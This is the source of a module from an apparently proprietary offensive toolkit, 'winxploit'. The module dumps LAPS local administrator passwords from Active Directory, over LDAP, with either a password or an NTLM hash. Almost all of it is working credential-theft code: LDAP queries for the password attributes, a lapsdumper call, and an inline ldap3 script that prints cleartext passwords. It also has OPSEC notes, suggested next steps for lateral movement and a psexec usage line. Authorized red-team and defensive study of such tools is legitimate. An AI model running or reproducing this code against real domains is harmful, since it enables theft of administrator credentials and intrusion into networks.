"""
winxploit.modules.ad.laps - LAPS Password Retrieval
=====================================================

Reads Local Administrator Password Solution (LAPS) passwords from
Active Directory via LDAP.  Supports both legacy LAPS
(``ms-Mcs-AdmPwd`` attribute) and Windows LAPS
(``msLAPS-Password`` / ``msLAPS-EncryptedPassword`` attributes).

**Mechanism**:

1. Authenticate to the target Domain Controller via LDAP.
2. Enumerate computer objects that have LAPS attributes set.
3. Read the LAPS password attribute:
   - **Legacy LAPS** (``ms-Mcs-AdmPwd``): Cleartext password stored in
     a simple string attribute.  Expiry tracked in ``ms-Mcs-AdmPwdExpirationTime``.
   - **Windows LAPS** (``msLAPS-Password``): JSON structure containing
     the account name, password, and expiry in ``msLAPS-PasswordExpirationTime``.
   - **Windows LAPS Encrypted** (``msLAPS-EncryptedPassword``): Encrypted
     blob requiring decryption with the DPAPI-NG key.

**OPSEC Considerations**:

- LAPS password reads are standard LDAP operations.
- Only users/groups granted explicit read permissions on the LAPS
  attributes can retrieve the passwords.
- Reads are logged as Event ID 4662 (DS Access) if auditing is enabled.
- No modifications are made to Active Directory.

**Prerequisites**:

- Valid domain credentials.
- Read permissions on ``ms-Mcs-AdmPwd`` or ``msLAPS-Password`` for
  the target computer objects.
- Network access to the Domain Controller on port 389 (LDAP).

MITRE ATT&CK:
    - T1555 (Credentials from Password Stores)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filters
_LDAP_LAPS_LEGACY = (
    "(&(objectCategory=computer)(ms-Mcs-AdmPwd=*))"
)
_LDAP_LAPS_WINDOWS = (
    "(&(objectCategory=computer)(|(msLAPS-Password=*)(msLAPS-EncryptedPassword=*)))"
)
_LDAP_LAPS_ALL = (
    "(&(objectCategory=computer)"
    "(|(ms-Mcs-AdmPwd=*)(msLAPS-Password=*)(msLAPS-EncryptedPassword=*)))"
)
_LDAP_LAPS_COMPUTER = (
    "(&(objectCategory=computer)(sAMAccountName={computer}))"
)

# LAPS attributes
_LEGACY_ATTRS = ["sAMAccountName", "dNSHostName", "ms-Mcs-AdmPwd", "ms-Mcs-AdmPwdExpirationTime"]
_WINDOWS_ATTRS = [
    "sAMAccountName", "dNSHostName",
    "msLAPS-Password", "msLAPS-EncryptedPassword",
    "msLAPS-PasswordExpirationTime",
]
_ALL_ATTRS = list(set(_LEGACY_ATTRS + _WINDOWS_ATTRS))

# Windows FILETIME epoch offset (ticks between 1601-01-01 and 1970-01-01)
_FILETIME_EPOCH_OFFSET = 116444736000000000
_TICKS_PER_SECOND = 10000000


class LAPSModule(BaseModule):
    """Read LAPS passwords from Active Directory for local administrator
    account access on domain-joined computers.

    Supports legacy LAPS (ms-Mcs-AdmPwd) and Windows LAPS
    (msLAPS-Password / msLAPS-EncryptedPassword).

    Typical usage::

        use ad/laps
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME helpdesk_admin
        set PASSWORD HelpDesk2024!
        set TARGET_COMPUTER WS01$
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/laps"
    description = (
        "Read LAPS passwords from AD -- legacy ms-Mcs-AdmPwd and "
        "Windows LAPS msLAPS-Password for local administrator access"
    )
    authors = [
        "Microsoft (LAPS design)",
        "Dirk-jan Mollema (LAPSDumper)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1555/",
        "https://github.com/n00py/LAPSDumper",
        "https://www.thehacker.recipes/ad/movement/dacl/readlapspassword",
        "https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview",
    ]
    mitre_attack = ["T1555"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "LDAP query for LAPS password attributes",
        "DS Access audit event (Event ID 4662) if enabled",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_COMPUTER",
            description="Specific computer to query (e.g. WS01$ or WS01)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LAPS_VERSION",
            description="LAPS version to query",
            option_type=OptionType.ENUM,
            required=True,
            default="auto",
            choices=["legacy", "windows", "auto"],
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check for LAPS-enabled computers with readable passwords."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        laps_version = self.get_option("LAPS_VERSION")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} not reachable on {rhost}",
            )

        laps_results = await self._enumerate_laps(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, laps_version, None,
        )

        if laps_results:
            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"Found {len(laps_results)} computer(s) with readable "
                    f"LAPS passwords"
                ),
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.7,
            details="No LAPS passwords readable (check permissions)",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Retrieve LAPS passwords from Active Directory."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_computer = self.get_option("TARGET_COMPUTER")
        laps_version = self.get_option("LAPS_VERSION")
        ldap_port = self.get_option("LDAP_PORT")

        output_lines.append("=" * 72)
        output_lines.append("  LAPS Password Retrieval")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {rhost}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  Auth user:     {domain}\\{username}")
        output_lines.append(f"  LAPS version:  {laps_version}")
        if target_computer:
            output_lines.append(f"  Target:        {target_computer}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Enumerate LAPS computers
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Querying LAPS attributes via LDAP ...")

            laps_results = await self._enumerate_laps(
                session, rhost, ldap_port, domain, username, password,
                ntlm_hash, laps_version, target_computer,
            )

            if not laps_results:
                return ModuleResult.failure(
                    error="No LAPS passwords found or readable",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Found {len(laps_results)} computer(s) with LAPS passwords"
            )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Display results
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Extracting LAPS passwords ...")
            output_lines.append("")
            output_lines.append(
                f"  {'COMPUTER':<25} {'LAPS TYPE':<12} {'ADMIN ACCOUNT':<20} "
                f"{'PASSWORD':<30} {'EXPIRY'}"
            )
            output_lines.append("  " + "-" * 110)

            for entry in laps_results:
                computer = entry.get("computer", "Unknown")
                laps_type = entry.get("laps_type", "Unknown")
                admin_user = entry.get("admin_account", "Administrator")
                laps_password = entry.get("password", "")
                expiry = entry.get("expiry", "N/A")

                output_lines.append(
                    f"  {computer:<25} {laps_type:<12} {admin_user:<20} "
                    f"{laps_password:<30} {expiry}"
                )

                credentials.append(CredentialInfo(
                    cred_type="plaintext",
                    domain=".",
                    username=admin_user,
                    value=laps_password,
                    source=f"LAPS ({laps_type}) on {computer}",
                ))

            output_lines.append("")

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("=" * 72)
            output_lines.append("  LAPS RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Computers with LAPS: {len(laps_results)}")
            output_lines.append(f"  Passwords recovered: {len(credentials)}")
            output_lines.append("")
            output_lines.append("  Usage:")
            output_lines.append(
                "    Use the recovered password for local admin access via "
                "SMB, WinRM, RDP, etc."
            )
            output_lines.append(
                "    psexec.py ./Administrator:<password>@<target>"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"LAPS retrieval failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "computers_found": len(laps_results),
                "passwords_recovered": len(credentials),
                "laps_results": laps_results,
            },
            credentials_found=credentials,
            mitre_techniques_used=["T1555"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "lateral/smbexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- LAPS enumeration
    # ======================================================================

    async def _enumerate_laps(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        laps_version: str,
        target_computer: str | None,
    ) -> list[dict[str, Any]]:
        """Query LDAP for LAPS passwords."""
        base_dn = self._domain_to_base_dn(domain)

        # Build LDAP filter
        if target_computer:
            computer_name = target_computer.rstrip("$") + "$"
            ldap_filter = _LDAP_LAPS_COMPUTER.format(computer=computer_name)
            attrs = _ALL_ATTRS
        elif laps_version == "legacy":
            ldap_filter = _LDAP_LAPS_LEGACY
            attrs = _LEGACY_ATTRS
        elif laps_version == "windows":
            ldap_filter = _LDAP_LAPS_WINDOWS
            attrs = _WINDOWS_ATTRS
        else:  # auto
            ldap_filter = _LDAP_LAPS_ALL
            attrs = _ALL_ATTRS

        # Try LAPSDumper or lapsdumper
        cmd_parts = [
            "lapsdumper.py", "-d", domain, "-l", rhost, "-u", username,
        ]
        if password:
            cmd_parts.extend(["-p", password])
        if ntlm_hash:
            cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(ntlm_hash)])

        cmd = " ".join(cmd_parts)
        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return self._parse_lapsdumper_output(stdout)
        except Exception:
            pass

        # Fallback: direct LDAP query
        attr_str = ",".join(f"'{a}'" for a in attrs)
        script = (
            f"python3 -c \"\n"
            f"import ldap3, json\n"
            f"s = ldap3.Server('{rhost}', port={ldap_port}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user='{domain}\\\\{username}', "
            f"password='{password or ''}', auto_bind=True)\n"
            f"c.search('{base_dn}', '{ldap_filter}', attributes=[{attr_str}])\n"
            f"results = []\n"
            f"for entry in c.entries:\n"
            f"    computer = str(entry.sAMAccountName) if hasattr(entry, 'sAMAccountName') else 'Unknown'\n"
            f"    result = {{'computer': computer}}\n"
            f"    # Legacy LAPS\n"
            f"    if hasattr(entry, 'ms-Mcs-AdmPwd') and entry['ms-Mcs-AdmPwd'].value:\n"
            f"        result['password'] = str(entry['ms-Mcs-AdmPwd'])\n"
            f"        result['laps_type'] = 'Legacy'\n"
            f"        result['admin_account'] = 'Administrator'\n"
            f"        if hasattr(entry, 'ms-Mcs-AdmPwdExpirationTime'):\n"
            f"            result['expiry'] = str(entry['ms-Mcs-AdmPwdExpirationTime'])\n"
            f"        else:\n"
            f"            result['expiry'] = 'N/A'\n"
            f"    # Windows LAPS\n"
            f"    elif hasattr(entry, 'msLAPS-Password') and entry['msLAPS-Password'].value:\n"
            f"        try:\n"
            f"            laps_json = json.loads(str(entry['msLAPS-Password']))\n"
            f"            result['password'] = laps_json.get('p', '')\n"
            f"            result['admin_account'] = laps_json.get('n', 'Administrator')\n"
            f"            result['laps_type'] = 'Windows'\n"
            f"            result['expiry'] = laps_json.get('t', 'N/A')\n"
            f"        except:\n"
            f"            result['password'] = str(entry['msLAPS-Password'])\n"
            f"            result['laps_type'] = 'Windows'\n"
            f"            result['admin_account'] = 'Administrator'\n"
            f"            result['expiry'] = 'N/A'\n"
            f"    # Encrypted Windows LAPS\n"
            f"    elif hasattr(entry, 'msLAPS-EncryptedPassword') and entry['msLAPS-EncryptedPassword'].value:\n"
            f"        result['password'] = '<ENCRYPTED - requires DPAPI-NG key>'\n"
            f"        result['laps_type'] = 'WinEncrypted'\n"
            f"        result['admin_account'] = 'Administrator'\n"
            f"        result['expiry'] = 'N/A'\n"
            f"    else:\n"
            f"        continue\n"
            f"    results.append(result)\n"
            f"print(json.dumps(results))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                return json.loads(stdout.strip())
        except Exception:
            pass

        return []

    def _parse_lapsdumper_output(self, output: str) -> list[dict[str, Any]]:
        """Parse LAPSDumper tool output."""
        results: list[dict[str, Any]] = []
        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("[") or line.startswith("-"):
                continue
            # Typical format: COMPUTER$   PASSWORD
            parts = line.split()
            if len(parts) >= 2:
                computer = parts[0].rstrip("$")
                laps_password = parts[-1]
                results.append({
                    "computer": computer,
                    "password": laps_password,
                    "laps_type": "auto",
                    "admin_account": "Administrator",
                    "expiry": "N/A",
                })
        return results

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))

    @staticmethod
    def _filetime_to_iso(filetime: int) -> str:
        """Convert Windows FILETIME to ISO 8601 timestamp string."""
        try:
            epoch_ticks = filetime - _FILETIME_EPOCH_OFFSET
            if epoch_ticks < 0:
                return "N/A"
            ts = epoch_ticks / _TICKS_PER_SECOND
            return datetime.fromtimestamp(ts, tz=UTC).isoformat()
        except (OSError, ValueError):
            return "N/A"
